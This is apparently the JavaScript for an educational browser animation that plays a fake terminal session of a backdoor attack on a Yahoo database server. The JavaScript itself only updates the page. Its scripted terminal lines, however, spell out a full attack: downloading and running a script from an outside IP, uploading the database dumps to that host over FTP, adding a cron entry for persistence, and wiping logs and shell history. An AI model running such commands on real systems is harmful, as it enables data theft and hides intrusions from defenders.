// Backdoor Attack Simulation JavaScript
// Terminal-based Backdoor Installation Module

let isRunning = false;
let commandIndex = 0;
let speed = 3;

// Terminal commands sequence
const terminalCommands = [
    // Phase 1: Reconnaissance
    { type: 'command', text: 'ssh admin@yahoo-db-primary.internal', phase: 'Reconnaissance' },
    {
        type: 'output', text: `Connecting to yahoo-db-primary.internal...
The authenticity of host 'yahoo-db-primary.internal' can't be established.
RSA key fingerprint is SHA256:nThbg6kXUpJWGl7E1IGOCspRomTxdCARLviKw6E5SY8.
Are you sure you want to continue connecting (yes/no)? yes
Warning: Permanently added 'yahoo-db-primary.internal' (RSA) to known hosts.
admin@yahoo-db-primary.internal's password: ********
Last login: Wed Dec 10 14:23:45 2014 from 10.0.0.1

Welcome to Yahoo! Database Server (Ubuntu 14.04.1 LTS)
 * Documentation:  https://help.yahoo.com/`, style: 'success'
    },

    { type: 'command', text: 'whoami' },
    { type: 'output', text: 'admin', style: 'success' },

    { type: 'command', text: 'uname -a' },
    { type: 'output', text: 'Linux yahoo-db-primary 3.13.0-39-generic #66-Ubuntu SMP x86_64 GNU/Linux' },

    { type: 'command', text: 'sudo -l', phase: 'Exploitation' },
    {
        type: 'output', text: `Matching Defaults entries for admin on yahoo-db-primary:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin

User admin may run the following commands on yahoo-db-primary:
    (ALL : ALL) ALL`, style: 'warning'
    },

    // Phase 2: Database Discovery
    { type: 'command', text: 'cd /var/yahoo/database && ls -la' },
    {
        type: 'output', text: `total 2936012800
drwxr-xr-x  5 mysql mysql       4096 Dec 10 08:00 .
drwxr-xr-x 12 root  root        4096 Dec  9 22:00 ..
-rw-r-----  1 mysql mysql 1288490189824 Dec 10 07:55 users_full.sql
-rw-r-----  1 mysql mysql  919249592320 Dec 10 07:55 passwords_encrypted.sql
-rw-r-----  1 mysql mysql  796917760000 Dec 10 07:55 security_questions.sql
-rw-r-----  1 mysql mysql      24576000 Dec 10 07:55 admin_accounts.sql
drwxr-x---  2 mysql mysql       4096 Dec  5 14:30 backups/`, style: 'success'
    },

    { type: 'command', text: 'head -20 users_full.sql' },
    {
        type: 'output', text: `-- Yahoo User Database Full Export
-- Generated: 2014-12-10 07:55:00 UTC
-- Total Records: 3,000,000,000

SET NAMES utf8mb4;
DROP TABLE IF EXISTS \`users\`;
CREATE TABLE \`users\` (
  \`id\` bigint(20) NOT NULL AUTO_INCREMENT,
  \`email\` varchar(255) NOT NULL,
  \`password_hash\` char(32) NOT NULL,
  \`full_name\` varchar(255) DEFAULT NULL,
  \`security_question\` varchar(255) DEFAULT NULL,
  \`security_answer_hash\` char(32) DEFAULT NULL,
  PRIMARY KEY (\`id\`)
) ENGINE=InnoDB;` },

    { type: 'command', text: 'mysql -u yahoo_admin -p -e "SELECT COUNT(*) FROM users;"' },
    {
        type: 'output', text: `Enter password: ********
+----------------+
| COUNT(*)       |
+----------------+
| 3000000000     |
+----------------+`, style: 'success'
    },

    // Phase 3: Backdoor Installation
    { type: 'command', text: 'wget http://185.123.45.67/backdoor.sh -O /tmp/backdoor.sh', phase: 'Persistence' },
    {
        type: 'output', text: `--2014-12-10 14:25:33--  http://185.123.45.67/backdoor.sh
Connecting to 185.123.45.67:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 2048 (2.0K) [application/x-sh]
Saving to: '/tmp/backdoor.sh'

/tmp/backdoor.sh     100%[===================>]   2.00K  --.-KB/s   in 0s

2014-12-10 14:25:33 (156 MB/s) - '/tmp/backdoor.sh' saved [2048/2048]`, style: 'warning'
    },

    { type: 'command', text: 'cat /tmp/backdoor.sh' },
    {
        type: 'output', text: `#!/bin/bash
# Yahoo Data Exfiltration Script
# ⚠️ SIMULATION ONLY

FTP_SERVER="185.123.45.67"
FTP_USER="data_collector"
DATA_DIR="/var/yahoo/database"

# Compress and upload
tar -czf /tmp/yahoo_data.tar.gz $DATA_DIR/*.sql
ftp -n $FTP_SERVER <<EOF
user $FTP_USER [REDACTED]
binary
put /tmp/yahoo_data.tar.gz
bye
EOF

echo "[+] Exfiltration complete!"`, style: 'error'
    },

    { type: 'command', text: 'chmod +x /tmp/backdoor.sh && sudo /tmp/backdoor.sh' },
    {
        type: 'output', text: `[sudo] password for admin: ********
[*] Compressing database files...
[*] Starting data transfer...`, style: 'warning'
    },

    // Phase 4: Data Exfiltration
    {
        type: 'output', text: `Connected to 185.123.45.67.
220 (vsFTPd 3.0.2)
331 Please specify the password.
230 Login successful.
200 Switching to Binary mode.`, phase: 'Exfiltration'
    },

    { type: 'progress', files: ['users_full.sql', 'passwords_encrypted.sql', 'security_questions.sql'] },

    {
        type: 'output', text: `226 Transfer complete.
2936012800000 bytes sent in 172800 secs (17.0 MB/s)
221 Goodbye.
[*] Cleaning traces...
[+] Exfiltration complete!

=== ATTACK SUMMARY ===
Total Data: 2.8 TB
Records: 3,000,000,000
Duration: 48 hours
Status: SUCCESS`, style: 'success'
    },

    // Phase 5: Persistence & Cleanup
    { type: 'command', text: '(crontab -l; echo "0 3 * * * /tmp/backdoor.sh") | crontab -', phase: 'Cleanup' },
    { type: 'output', text: '' },

    { type: 'command', text: 'crontab -l' },
    {
        type: 'output', text: `# Crontab for admin
0 3 * * * /tmp/backdoor.sh`, style: 'warning'
    },

    { type: 'command', text: 'echo "" > /var/log/auth.log && echo "" > /var/log/syslog' },
    { type: 'output', text: '' },

    { type: 'command', text: 'history -c && rm -f ~/.bash_history' },
    { type: 'output', text: '' },

    { type: 'command', text: 'exit' },
    {
        type: 'output', text: `logout
Connection to yahoo-db-primary.internal closed.`, style: 'success'
    },

    { type: 'complete' }
];

// Initialize
document.addEventListener('DOMContentLoaded', () => {
    document.getElementById('speed-control').addEventListener('input', (e) => {
        speed = parseInt(e.target.value);
        document.getElementById('speed-value').textContent = speed + 'x';
    });
});

// Start backdoor simulation
async function startBackdoorSimulation() {
    if (isRunning) return;
    isRunning = true;
    commandIndex = 0;

    const terminal = document.getElementById('terminal');
    const btnStart = document.getElementById('btn-start');
    const btnReset = document.getElementById('btn-reset');
    const statusBadge = document.getElementById('status-badge');
    const connectionStatus = document.getElementById('connection-status');

    btnStart.style.display = 'none';
    btnReset.style.display = 'inline-flex';
    statusBadge.textContent = 'Running';
    statusBadge.className = 'badge badge-success';

    // Clear terminal
    terminal.innerHTML = '';

    // Process commands
    for (let i = 0; i < terminalCommands.length; i++) {
        if (!isRunning) break;

        const cmd = terminalCommands[i];

        // Update phase
        if (cmd.phase) {
            document.getElementById('stat-phase').textContent = cmd.phase;
        }

        // Update progress
        document.getElementById('progress-text').textContent = `${i + 1} / ${terminalCommands.length} commands`;

        if (cmd.type === 'command') {
            connectionStatus.classList.remove('bg-yellow-500');
            connectionStatus.classList.add('bg-green-500');
            await addTerminalLine(terminal, cmd.text, 'command');
            await delay(getDelay(500));
        } else if (cmd.type === 'output') {
            await addTerminalOutput(terminal, cmd.text, cmd.style);
            await delay(getDelay(300));
        } else if (cmd.type === 'progress') {
            await simulateFileTransfer(terminal);
        } else if (cmd.type === 'complete') {
            await showCompletion();
        }
    }

    statusBadge.textContent = 'Completed';
    statusBadge.className = 'badge badge-success';
    connectionStatus.classList.remove('bg-green-500');
    connectionStatus.classList.add('bg-gray-500');
}

// Add command line to terminal
function addTerminalLine(container, text, type) {
    return new Promise(resolve => {
        const line = document.createElement('div');
        line.className = 'terminal-line mb-1';

        if (type === 'command') {
            line.innerHTML = `<span class="text-cyan-400">admin@yahoo-db:~$ </span><span class="text-white"></span><span class="cursor-blink"></span>`;
            container.appendChild(line);
            container.scrollTop = container.scrollHeight;

            // Typing effect
            const textSpan = line.querySelector('.text-white');
            const cursor = line.querySelector('.cursor-blink');
            let charIndex = 0;

            const typeInterval = setInterval(() => {
                if (charIndex < text.length) {
                    textSpan.textContent += text[charIndex];
                    charIndex++;
                } else {
                    clearInterval(typeInterval);
                    cursor.remove();
                    resolve();
                }
            }, 30 / speed);
        } else {
            line.textContent = text;
            container.appendChild(line);
            container.scrollTop = container.scrollHeight;
            resolve();
        }
    });
}

// Add output to terminal
function addTerminalOutput(container, text, style = '') {
    return new Promise(resolve => {
        if (!text) {
            resolve();
            return;
        }

        const lines = text.split('\n');
        let lineIndex = 0;

        const addLine = () => {
            if (lineIndex < lines.length) {
                const line = document.createElement('div');
                line.className = 'terminal-line';

                if (style === 'success') {
                    line.classList.add('text-green-400');
                } else if (style === 'warning') {
                    line.classList.add('text-yellow-400');
                } else if (style === 'error') {
                    line.classList.add('text-red-400');
                } else {
                    line.classList.add('text-gray-400');
                }

                line.textContent = lines[lineIndex];
                container.appendChild(line);
                container.scrollTop = container.scrollHeight;
                lineIndex++;

                setTimeout(addLine, 20 / speed);
            } else {
                resolve();
            }
        };

        addLine();
    });
}

// Simulate file transfer with progress
async function simulateFileTransfer(container) {
    const transferPanel = document.getElementById('transfer-panel');
    transferPanel.style.display = 'block';

    const files = [
        { name: 'users_full.sql', size: 1200, id: 1 },
        { name: 'passwords_encrypted.sql', size: 856, id: 2 },
        { name: 'security_questions.sql', size: 742, id: 3 }
    ];

    const totalSize = 2800; // GB
    let transferred = 0;

    for (const file of files) {
        for (let progress = 0; progress <= 100; progress += 5) {
            if (!isRunning) return;

            document.getElementById(`file${file.id}-progress`).style.width = progress + '%';
            document.getElementById(`file${file.id}-status`).textContent = progress + '%';

            const fileTransferred = (file.size * progress / 100);
            const currentTransferred = transferred + fileTransferred;

            document.getElementById('total-transferred').textContent = currentTransferred.toFixed(0) + ' GB';
            document.getElementById('stat-size').textContent = currentTransferred.toFixed(0) + ' GB';
            document.getElementById('stat-speed').textContent = (Math.random() * 500 + 500).toFixed(0) + ' MB/s';
            document.getElementById('stat-records').textContent = formatNumber(Math.floor(currentTransferred / totalSize * 3000000000));

            const remaining = totalSize - currentTransferred;
            const eta = Math.floor(remaining / 0.5);
            document.getElementById('eta').textContent = formatETA(eta);

            await delay(50 / speed);
        }
        transferred += file.size;
    }

    document.getElementById('stat-records').textContent = '3B';
    document.getElementById('stat-size').textContent = '2.8 TB';
}

// Show completion
async function showCompletion() {
    const completionPanel = document.getElementById('completion-panel');
    completionPanel.style.display = 'block';
    completionPanel.scrollIntoView({ behavior: 'smooth' });
}

// Reset simulation
function resetSimulation() {
    isRunning = false;
    commandIndex = 0;

    document.getElementById('terminal').innerHTML = `
    <div class="text-gray-500">
      <pre>
╔══════════════════════════════════════════════════════════════════╗
║                                                                  ║
║   ██╗   ██╗ █████╗ ██╗  ██╗ ██████╗  ██████╗                    ║
║   ╚██╗ ██╔╝██╔══██╗██║  ██║██╔═══██╗██╔═══██╗                   ║
║    ╚████╔╝ ███████║███████║██║   ██║██║   ██║                   ║
║     ╚██╔╝  ██╔══██║██╔══██║██║   ██║██║   ██║                   ║
║      ██║   ██║  ██║██║  ██║╚██████╔╝╚██████╔╝                   ║
║      ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝                    ║
║                                                                  ║
║   BACKDOOR INSTALLATION SIMULATOR                                ║
║   ⚠️  EDUCATIONAL PURPOSE ONLY                                   ║
║                                                                  ║
╚══════════════════════════════════════════════════════════════════╝
      </pre>
      <p class="mt-4">Press <span class="text-green-400">"Başlat"</span> to begin the backdoor installation simulation...</p>
    </div>
  `;

    document.getElementById('btn-start').style.display = 'inline-flex';
    document.getElementById('btn-reset').style.display = 'none';
    document.getElementById('status-badge').textContent = 'Ready';
    document.getElementById('status-badge').className = 'badge badge-warning';
    document.getElementById('connection-status').className = 'w-2 h-2 rounded-full bg-yellow-500';
    document.getElementById('progress-text').textContent = '0 / 25 commands';
    document.getElementById('transfer-panel').style.display = 'none';
    document.getElementById('completion-panel').style.display = 'none';
    document.getElementById('stat-records').textContent = '0';
    document.getElementById('stat-size').textContent = '0 GB';
    document.getElementById('stat-speed').textContent = '0 MB/s';
    document.getElementById('stat-phase').textContent = 'Hazır';

    // Reset file progress
    for (let i = 1; i <= 3; i++) {
        document.getElementById(`file${i}-progress`).style.width = '0%';
        document.getElementById(`file${i}-status`).textContent = '0%';
    }
}

// Helper functions
function delay(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

function getDelay(baseDelay) {
    return baseDelay / speed;
}

function formatNumber(num) {
    if (num >= 1000000000) {
        return (num / 1000000000).toFixed(1) + 'B';
    } else if (num >= 1000000) {
        return (num / 1000000).toFixed(0) + 'M';
    } else if (num >= 1000) {
        return (num / 1000).toFixed(0) + 'K';
    }
    return num.toString();
}

function formatETA(seconds) {
    if (seconds > 3600) {
        const hours = Math.floor(seconds / 3600);
        const mins = Math.floor((seconds % 3600) / 60);
        return `${hours}h ${mins}m`;
    } else if (seconds > 60) {
        const mins = Math.floor(seconds / 60);
        const secs = seconds % 60;
        return `${mins}m ${secs}s`;
    }
    return `${seconds}s`;
}
